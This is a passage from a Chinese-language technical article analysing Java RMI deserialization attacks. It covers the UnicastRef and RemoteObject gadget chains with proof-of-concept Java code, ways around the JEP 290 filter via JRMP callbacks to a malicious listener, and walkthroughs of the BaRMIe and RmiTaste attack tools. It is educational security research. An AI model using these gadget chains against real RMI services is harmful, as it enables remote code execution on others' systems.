                            TCPTransport.listen()
```

这部分对应的就是 ysoserial.payloads.JRMPListener 这个 gadget，可以结合 ysoserial.exploit.JRMPListener 来使用。

但 ysoserial 是使用了 UnicastRemoteObject 的子类 ActivationGroupImpl 作为实例，我们是直接使用 unsafe 直接创建了 UnicastRemoteObject 对象，没有使用子类，大同小异。

## 2. UnicastRef

`sun.rmi.server.UnicastRef` 类实现了 Externalizable 接口，因此在其反序列化时，会调用其 `readExternal` 方法执行额外的逻辑。

UnicastRef 的 `readExternal` 方法调用 `LiveRef.read(var1, false)` 方法来还原成员变量 `LiveRef ref` 属性。

![](./images/54.webp)

LiveRef 的 `read` 方法在创建 LiveRef 对象后，调用 DGCClient 的 registerRefs 方法来将其在环境中进行注册。

![](./images/55.webp)

调用 `DGCClient$EndpointEntry#registerRefs` 方法

![](./images/56.webp)

继续调用 `makeDirtyCall` 方法

![](./images/57.webp)

最后是调用 DGC 实现类实际是 DGCImpl_Stub 的 `dirty` 方法进行通信触发反序列化。

![](./images/58.webp)

因此可以看出，在 UnicastRef 进行反序列化时，会触发 DGC 通信及 dirty 方法调用，此时如果与一个恶意服务通信，返回恶意数据流，则会造成反序列化漏洞。

利用代码：

```java
public class UnicastRef1 {

	public static void main(String[] args) throws Exception {

		String host = "127.0.0.1";
		int    port = 12233;

		ObjID       id  = new ObjID(new Random().nextInt()); // RMI registry
		TCPEndpoint te  = new TCPEndpoint(host, port);
		UnicastRef  ref = new UnicastRef(new LiveRef(id, te, false));

		SerializeUtil.writeObjectToFile(ref);
		SerializeUtil.readFileObject();
	}
}
```

反序列化调用链为：

```
UnicastRemoteObject.readObject()
    UnicastRemoteObject.reexport()
        UnicastRemoteObject.exportObject()
            UnicastServerRef.exportObject()
                LiveRef.exportObject()
                    TCPEndpoint.exportObject()
                        TCPTransport.exportObject()
                            TCPTransport.listen()
```

恶意服务端可以结合 ysoserial.exploit.JRMPListener 来使用。

这条链是 lpwd 师傅提交的利用链，是在 ysoserial 的精简，也就是下面要说的链。

## 3. RemoteObject

RemoteObject 是几乎所有 RMI 远程调用类的父类。这个类也可以用来触发反序列化漏洞。

RemoteObject 的 readObject 方法会先反序列化成员变量 `RemoteRef ref` ，最后调用其 readExternal 方法，可以用来触发上一条 UnicastRef 链。

![](./images/59.webp)

因此我们随便找一个 RemoteObject 的子类，在其实例中放入 UnicastRef 对象，反序列化时均可触发利用链。例如如下利用代码，

```java
public class RemoteObject1 {

	public static void main(String[] args) throws Exception {

		String host = "127.0.0.1";
		int    port = 12233;

		ObjID       id  = new ObjID(new Random().nextInt()); // RMI registry
		TCPEndpoint te  = new TCPEndpoint(host, port);
		UnicastRef  ref = new UnicastRef(new LiveRef(id, te, false));

		RMIServerImpl_Stub stub = new RMIServerImpl_Stub(ref);

		//  ysoserial 中使用 RemoteObjectInvocationHandler
//		RemoteObjectInvocationHandler obj = new RemoteObjectInvocationHandler(ref);
//		Registry proxy = (Registry) Proxy.newProxyInstance(RemoteObject1.class.getClassLoader(), new Class[]{Registry.class}, obj);

		SerializeUtil.writeObjectToFile(stub);
		SerializeUtil.readFileObject();
	}

}
```

ysoserial 使用 RemoteObjectInvocationHandler 的代理类作为反序列化的入口点，相当于是 UnicastRef 的延长链。

这部分对应的就是 ysoserial.payloads.JRMPClient 这个 gadget，恶意服务端可以结合 ysoserial.exploit.JRMPListener 来使用。

# 六、入深

深入之前我先声明一下：其实还有利用 Registry 和 Server 之间相互攻击的情况，但是由于实际环境中二者往往是一起的，因此探究此类攻击行为意义不大，在本文中将会省略。

本章将会继续深入讨论一下在 RMI 攻击中的一些攻防和绕过的相关技术细节，对于一些 RMI 自身逻辑的更新细节，啦啦师傅的[两篇文章](https://xz.aliyun.com/t/7932)有所涉猎，这里也不进行复制粘贴了，主要讨论一下 JEP 290。

## JEP 290

JEP290 是 Java 底层为了缓解反序列化攻击提出的一种解决方案，描述网址[点这里](https://openjdk.java.net/jeps/290)。这是一个针对 JAVA 9 提出的安全特性，但同时对 JDK 6,7,8 都进行了支持，在 JDK 6u141、JDK 7u131、JDK 8u121 版本进行了更新。

JEP 290 主要提供了几个机制：

- 提供了一种灵活的机制，将可反序列化的类从任意类限制为上下文相关的类（黑白名单）；
- 限制反序列化的调用深度和复杂度；
- 为 RMI export 的对象设置了验证机制；
- 提供一个全局过滤器，可以在 properties 或配置文件中进行配置。

JEP 290 在我的历史文章里没有讨论过，这里我也是边学边写，主要是看了 kejaly 师傅的[这篇文章](https://paper.seebug.org/1689/) 、隐形人真忙师傅的[这篇文章](https://paper.seebug.org/454/)、Y4er 师傅的[这篇文章](https://y4er.com/post/bypass-jep290/)，对此没有基础的读者可以先看这三篇文章学习，这里重点关注对于 RMI 相关利用的影响。

随着 JEP 290 的更新，RMI 首先在 RegistryImpl 类中引入了一个 registryFilter 方法，用来过滤在 RMI 调用产生的反序列化过程中允许的序列化类，判断代码如下，可以看到，除了基础类型之外，RegistryImpl 采用了白名单的方式限制了允许序列化的类型。

![](./images/60.webp)

DGC 层对应的 DGCImpl 也引入了 checkInput 方法：

![](./images/61.webp)

在这种情况下，直接使用 CC 一类的 gadget 就完全失效了，但是在第五章反序列化 Gadgets 里提到的 UnicastRef/RemoteObject 利用链配合 ysoserial.exploit.JRMPListener 依旧是可以使用的。

这个利用链的大致流程就是：攻击者发送 payload 让目标服务器发起一个 JRMP 请求去链接我们的 JRMP 服务器，然后接受并反序列化我们 JRMP 服务器返回的报错信息，反序列化的时候通过 RMI 注册端内部的利用链（比如 CC）完成命令执行。

除此之外 An Trinh 师傅还公布了他对 JEP 290 的绕过方式，被收录在[这篇文章](https://mogwailabs.de/en/blog/2019/03/attacking-java-rmi-services-after-jep-290/)中。

我没细看，但感觉是个套娃行为，最终触发点还是 UnicastRef。有兴趣的师傅可以跟一下。啦啦师傅的文章里也有分析。

# 七、扩展

以上关于 RMI 攻击的分析，大多数都是白盒的，理想式的分析，那在实际情况中，如果遇到了一个 RMI 服务，究竟该如何攻击呢？

在学习 RMI 攻击的相关过程中，发现两个攻击 RMI 的开源项目，先来学习一下这些项目。

## BaRMIe

[BaRMIe](https://github.com/NickstaDB/BaRMIe) 由 Nicky Bloor (@NickstaDB) 编写，主要提供了两种功能： enum 和 attack。程序里的注释写的很详细，重点关注一下核心实现。

首先来看下 enum 功能，此功能由 `nb.barmie.modes.enumeration.EnumerationTask#run` 方法实现，核心方法在 `nb.barmie.modes.enumeration.RMIEnumerator#enumerateEndpoint` 中：

![](./images/62.webp)

首先还是利用 `LocateRegistry.getRegistry()` 方法创建本地的 Registry 代理。

![](./images/63.webp)

获取一个随机名称，然后调用 unbind 方法去解绑，如果抛出 NotBoundException 异常，则证明我们存在远程对 registry 进行操作的可能。

![](./images/64.webp)

创建一个 TCP 代理，用来获取在 RMI 通信过程中产生的数据包，并重新通过代理与 Registry 端进行通信，BaRMIe 从代理中读取流数据并自行实现解析逻辑，从而避免攻击者端在反序列化时由于没有具体接口而导致 "Class.forName" 报错。

![](./images/65.webp)

调用 `list` 方法获取 Registry 端绑定的服务名，并且循环使用 `lookup` 方法去获取对应的服务对象动态代理，这中间产生的流量会被 RMIReturnDataCapturingProxy 这个代理类捕获到，然后通过 RMIReplyDataParser 的 `extractObjectDetails` 方法解析远程服务对象的相关信息。

![](./images/66.webp)

解析后 `EnumerationTask#run` 会整理及打印远程服务对象的相关信息，以及是否能够对此 Registry 进行远程操作（bind/unbind/rebind）。

![](./images/67.webp)

接下来会尝试匹配 BaRMIe 内置的一些攻击手段，如果匹配到了将会打印信息：

![](./images/68.webp)

主要是包括 Axiom 文件操作、SpringFramework 里的反序列化、JMX 反序列化、非法 bind 等，循环调用这些内置 payload 中的 `canAttackEndpoint` 方法进行测试，在这一步不会直接实施攻击，在这一步均是测试 payload。

![](./images/69.webp)

如果判断可能存在反序列化攻击，则继续尝试查找可用的反序列化 gadget：

![](./images/70.webp)

BaRMIe 支持的反序列化 payload 支持如下：

![](./images/71.webp)

最后是整合信息及打印，效果如下：

![](./images/72.webp)

接下来看下 attack 功能，此功能由 `nb.barmie.modes.attack.AttackMode#run` 方法实现，首先依旧是调用 `RMIEnumerator#enumerateEndpoint` 方法来枚举并尝试攻击，获取可用的攻击手段。

![](./images/73.webp)

接下来就是根据选择不同的攻击方式，进入不同的菜单，输入不同的参数，发起不同的攻击，最后都是调用 `nb.barmie.modes.attack.RMIAttack` 各个实现类的 executeAttack 方法。

![](./images/74.webp)

使用流程如下，首先选择攻击目标：

![](./images/75.webp)

选择可用的攻击方式，例如我这里是反序列化：

![](./images/76.webp)

选择反序列化 gadget ：

![](./images/77.webp)

输入命令，拼接 payload 并执行，弹出计算器。

![](./images/78.webp)

可以看到，BaRMIe 针对我们在本文讨论的 RMI 攻击主要是提供了使用 bind 方式攻击 Registry 的攻击，除此之外 BaRMIe 提供了利用一些框架和组件注册的服务进行攻击。

## RmiTaste

[RmiTaste](https://github.com/STMCyber/RmiTaste) 是 @_mzer0 在参考了 BaRMIe 之后编写的攻击工具，并且结合 ysoserial 生成利用 gadget。其实 BaRMIe 也是用的 ysoserial 的 payload，但是 RmiTaste 是直接调用。

RmiTaste 提供了 4 种模式：conn，enum，attack，call：

- conn：测试与目标 Registry 的连接

  ![](./images/79.webp)
- enum：枚举 Registry 中注册的服务

  ![](./images/80.webp)
- attack： 指定反序列化 payload 攻击 Server 端

  ![](./images/81.webp)
- call：调用服务中的方法，需要在本地有跟服务端一样的接口

  ![](./images/82.webp)

RmiTaste 的代码清晰可读，并且有部分实现思路与 BaRMIe 相同，这里我就不一一解读，感兴趣的读者自行阅读和测试。

最关键的 attack 逻辑在 `m0.rmitaste.rmi.exploit.Attack#invokeMethodPayload` 方法中：

![](./images/83.webp)

这跟我们在攻击 Server 端时下断点修改的思路是一样的，所以 RmiTaste 是攻击 Server 端的实现逻辑。

以上两个工具都提供了攻击 RMI 的一部分能力，但是很显然没有覆盖完全本章的涉及到的全部内容，也并不支持 JEP 290 的 bypass，在测试过程中也发现了若干 BUG，不过依旧都是非常优秀的工具。

# 八、总结

本篇文章介绍了 RMI ，测试了 RMI 的使用，分析了 RMI 实现的部分流程和源码，针对 RMI 中不同角色的端攻击进行了攻击测试及漏洞成因分析，然后分析了 RMI 包下一些类的实现机制导致的反序列化 gadget，然后简单深入了一下 JEP 290 的影响和绕过，最后学习了两个攻击 RMI 的项目的实现方式。

作为入门及了解目前学到这部分感觉就差不多了，但是这里还有几个点的分析没有做：

1. JEP 290 详解。
2. 为什么 UnicastRef 的 payload 能绕 JEP 290 ？
3. 目前能绕 JEP 290 的 POC 貌似都需要反连，服务器不出网，能不能绕？
4. JRMP 协议解析及实现。
5. DGC 层。
6. 攻击 Client 端实战 —— 反制红队 or 蜜罐。

日后有时间慢慢细说吧。

# 九、使用 RASP 防御

我是一条小青龙，小青龙，小青龙，我有许多小秘密，小秘密，小秘密，我有许多的秘密，就不告诉你，就不告诉你，就~不~告~诉~你~~

# 十、引用

<https://paper.seebug.org/1091/>

<https://www.cnblogs.com/binarylei/p/12115986.html>

<https://xz.aliyun.com/t/7079>

<https://www.oreilly.com/library/view/learning-java/1565927184/ch11s04.html>

<http://www.codersec.net/2018/09/%E4%B8%80%E6%AC%A1%E6%94%BB%E5%87%BB%E5%86%85%E7%BD%91rmi%E6%9C%8D%E5%8A%A1%E7%9A%84%E6%B7%B1%E6%80%9D/>

<https://lalajun.github.io/2020/06/22/RMI%20%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-%E6%B7%B1%E5%85%A5-%E4%B8%8A/>

<https://lalajun.github.io/2020/06/22/RMI%20%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-%E6%B7%B1%E5%85%A5-%E4%B8%8B/>

<https://github.com/lalajun/RMIDeserialize>

<https://github.com/NickstaDB/BaRMIe>

[https://javasec.org](https://zhishihezi.net/endpoint/richtext/6afc74481673af6429d96f73c340f7bc?event=436b34f44b9f95fd3aa8667f1ad451b173526ab5441d9f64bd62d183bed109b0ea1aaaa23c5207a446fa6de9f588db3958e8cd5c825d7d5216199d64338d9d00571152a420cac6258bd33ad949557d182c6ff5f5474f62c9815a8cca721c910502a64422f5bb96989f53cef2ae22d07a1ce71282863f5769d1661fd52e3b1970c1dba0b488dc02b9a345ec36cad6c7cd53afd7f10083e357f268fd3248ccfd7d5b11e47226e96d2f2a3033ee546b961d6cd75285ec2ae0f06ba0573b5d9fb4f11819d3dfd64d4cff04450762cdecfd051e990a1419cb198b787b39ec8f4d81c26ab3b7c18b2aa0744c225e3c03a3e5dea56235a6ab0492564966864571403796#0)

<https://mogwailabs.de/en/blog/2019/03/attacking-java-rmi-services-after-jep-290/>

<https://mogwailabs.de/blog/2020/02/an-trinhs-rmi-registry-bypass/>

<https://github.com/mogwailabs/rmi-deserialization>

<https://www.anquanke.com/post/id/200860>

<https://mp.weixin.qq.com/s/TbaRFaAQlT25ASmdTK_UOg>

<http://www.code2sec.com/cve-2017-3241-java-rmi-registrybindfan-xu-lie-hua-lou-dong.html>

<https://mp.weixin.qq.com/s/5xHPCklm3IyBn7vc5_OiUA>

<https://github.com/threedr3am/ysoserial>

<https://y4er.com/post/bypass-jep290/>

<https://openjdk.java.net/jeps/290>

<https://paper.seebug.org/1689/>

<https://forum.butian.net/share/709>
